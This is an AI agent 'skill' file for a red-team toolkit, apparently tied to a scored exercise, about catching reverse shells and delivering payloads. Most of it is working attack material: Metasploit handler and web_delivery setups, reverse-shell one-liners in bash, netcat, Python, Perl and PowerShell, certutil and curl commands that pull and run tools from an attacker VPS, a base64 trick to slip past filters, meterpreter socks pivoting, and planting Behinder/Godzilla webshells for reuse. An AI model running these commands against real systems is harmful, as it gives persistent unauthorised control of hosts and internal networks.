---
name: shell-handler
description: Reverse shells and payload delivery: start an MSF/nc/socat listener on the VPS to catch the shell, or have the target pull the payload itself
whenToUse: When you need an RCE/command-execution callback, delivery of follow-up payloads, or to turn one-shot command execution into an interactive session
role: exploit
enabled: true
---

# Reverse shells and payload delivery (getting a callback session)

> **Load the VPS configuration first**: every `$REDTEAM_VPS_HOST` / `$VPS_USER` in this skill comes from the local configuration,
> written to `$DSH_HOME/.env` by `bash $DSH_HOME/redteam/setup.sh` on first run. Source it once before each command:
> ```bash
> set -a; . "$DSH_HOME/.env" 2>/dev/null || . "$HOME/.dsh/.env"; set +a
> VPS_USER="${REDTEAM_VPS_USER:-ubuntu}"; VPS="$REDTEAM_VPS_HOST"
> ```
> If it was never configured, run `setup.sh` once (skill `redteam-setup`); it also verifies SSH connectivity and the payload service.

**Command execution is not a session**. A one-shot `?cmd=whoami` only proves there is a hole; it cannot sustain operations. This skill turns "can execute commands"
into a **stable, interactive, reusable** callback session, and delivers follow-up payloads (shells, tunnels, scanners).

## Local infrastructure

| Item | Value |
| --- | --- |
| VPS | `$REDTEAM_VPS_HOST` (SSH port 22, private key `$DSH_HOME/redteam/toolkit/vps/id_rsa`) |
| Payload distribution | `http://$REDTEAM_VPS_HOST:9100/` (fscan/gogo/Behinder/Godzilla shells are already synced) |
| Listener port range | `9000-9999` |
| Session management | `tmux` (listeners must run inside tmux, otherwise they are lost on disconnect) |
| Local tools | `nc`, `socat`, `msfconsole` 6.5.3 (`exploit/multi/handler` and `exploit/multi/script/web_delivery` verified present) |

Companion skills: `vps-reverse-shell` (the concrete VPS login and listener operations), `webshell-toolkit` (landing a Behinder/Godzilla shell).

## 1. Choosing one: when to use which

| Scenario | Use |
| --- | --- |
| **Quick verification** (just run one command and see the output) | `nc -lvnp <port>` + a bash/python reverse shell on the target; good enough if it works |
| **Long-lived operation / file transfer / tunnels** (**the main path**) | **MSF `multi/handler`** (auto-reconnect, can upgrade to meterpreter, can open socks) |
| **The target can only make HTTP(S) outbound** | `web_delivery` (MSF generates a one-liner; the target pulls the payload) |
| **Windows target, needs to be stable** | MSF handler + a `shell_to_meterpreter` upgrade |
| **Need to proxy internal traffic back** | once you have a shell, **do not** proxy through the shell — land a WebShell → `suo5-tunnel` (see that skill) |

## 2. MSF handler (the recommended main path)

```bash
# 1) Start a listener inside tmux on the VPS (this machine or the VPS works, depending on callback direction)
tmux new -s handler
msfconsole -q

msf6 > use exploit/multi/handler
msf6 > set payload linux/x64/meterpreter/reverse_tcp   # Windows: windows/x64/meterpreter/reverse_tcp
msf6 > set LHOST $REDTEAM_VPS_HOST
msf6 > set LPORT 9001
msf6 > set ExitOnSession false      # key: do not exit when a session drops; keep waiting for reconnects
msf6 > exploit -j                    # background listener
```

**Confirm the port is free before starting the listener**: `ss -lntp | grep 9001`; the VPS security group must allow that port.

Full example of a one-shot delivery plus catching the session:
```bash
# target side (assuming you have a command execution point)
bash -c 'bash -i >& /dev/tcp/$REDTEAM_VPS_HOST/9001 0>&1'
# when bash is unavailable use another one (see the table below)
```

## 3. One-line reverse shells per language (choose by target environment)

```bash
# Linux - bash
bash -i >& /dev/tcp/<IP>/<PORT> 0>&1
# Linux - no bash (sh + nc)
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc <IP> <PORT> > /tmp/f
# Linux - python3
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<IP>",<PORT>));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call(["/bin/sh","-i"])'
# Linux - perl
perl -e 'use Socket;$i="<IP>";$p=<PORT>;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'
# Windows - powershell (mind escaping and the execution policy)
powershell -nop -w hidden -c "$c=New-Object Net.Sockets.TCPClient('<IP>',<PORT>);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length)}"
# Windows - download a payload with certutil, then execute it
certutil -urlcache -split -f http://$REDTEAM_VPS_HOST:9100/fscan.exe C:\Windows\Temp\f.exe && C:\Windows\Temp\f.exe -h 10.0.0.0/24
# Linux - download a payload with curl/wget
curl -s http://$REDTEAM_VPS_HOST:9100/gogo -o /tmp/gogo && chmod +x /tmp/gogo && /tmp/gogo -i 10.0.0.0/24 -m ss
```

**Encoding bypass**: when spaces/quotes in the command get blocked, base64-encode it and decode on the other side:
```bash
# generate (local)
echo -n 'bash -i >& /dev/tcp/$REDTEAM_VPS_HOST/9001 0>&1' | base64 -w0
# execute on the target
echo <BASE64> | base64 -d | bash
```

## 4. MSF web_delivery (when only HTTP egress works)

```bash
msf6 > use exploit/multi/script/web_delivery
msf6 > set target 7              # 7 = Linux Python (run show targets first to see the list)
msf6 > set payload python/meterpreter/reverse_tcp
msf6 > set LHOST $REDTEAM_VPS_HOST
msf6 > set LPORT 9002
msf6 > exploit -j
# MSF prints a one-line command (of the form python -c "import urllib.request;...");
# drop it into the target's command execution point → the target pulls the payload → session established
```

## 5. Upgrading and maintaining

```bash
# upgrade the shell to meterpreter (can open socks, transfer files, escalate)
msf6 > sessions -l
msf6 > sessions -u <id>            # or use post/multi/manage/shell_to_meterpreter

# open an internal socks proxy through meterpreter
meterpreter > run autoroute -s 10.0.0.0/24
meterpreter > background
msf6 > use auxiliary/server/socks_proxy
msf6 > set SRVPORT 1080
msf6 > set VERSION 5
msf6 > exploit -j
# afterwards point proxychains at 127.0.0.1:1080 to reach the internal network
```
> ⚠️ Scoring rule: **a proxy running only on your own VPS does not count as a tunnel**. Internal targets reached through meterpreter autoroute count as
> `entry_kind=target-agent` (relayed through a process you already control on the target); when registering `redteam_tunnel_add` you must state the target-side end clearly.

## 6. Discipline (must follow)

1. **Listeners must run inside tmux**: an SSH disconnect kills the listener and the session is gone. `tmux new -s handler` / `tmux a -t handler`.
2. **Probe the port for availability first**, allow it in the VPS security group; do not open too many listeners on one machine at once (use the 9000-9999 range in order).
3. **A reverse shell is the target connecting outward**: if the target's egress is restricted, try HTTP(S) egress first (80/443/8080);
   if it has no egress at all, only a WebShell + tunnel works (`suo5-tunnel`).
4. **Do not run payloads that restart services on production systems**; for escalation/kernel-exploit work assess the restart risk first.
5. **Sessions must be registered**: as soon as you have a shell, run `redteam_session_check` so it is usable later; for tunnel registration see `redteam_tunnel_add`.

## 7. Output and persistence (mandatory)

1. **Score immediately when you get the callback session**: `redteam_score_hit` (`server-host` / `server-host`), with `evidence` written as "asset | shell type and privilege" (e.g. `10.0.0.5 | root shell (uid=0)`).
2. **Register the session**: `redteam_access_add` (`method=reverse-shell`, with `target`, `user`, `privilege`, listener address and port stated clearly).
3. **Register the tunnel** (if you used it to reach the internal network): `redteam_tunnel_add`; `entry_kind` must state the target-side end
   (`target-outbound`=target reverse shell / target runs the frp client, `target-http`=suo5 through the target's WebShell, `target-agent`=relayed through a process already controlled on the target),
   then verify connectivity for real with `redteam_session_check`.
4. For each key action, `redteam_chain_add`: `stage_code=internet` (gaining access on the internet side) / `boundary` (building tunnels) / `internal`;
   put the **actual command text** in `tool` (including the full reverse command or MSF config), and an output summary in `result` (e.g. `uid=0(root) gid=0(root)`).
5. **Deliver an entry the user can reuse**: prefer landing a **Behinder/Godzilla shell** (skill `webshell-toolkit`) — the user can connect and operate directly from the console;
   for a temporary reverse session, say "this is a one-time session, not a deliverable entry".
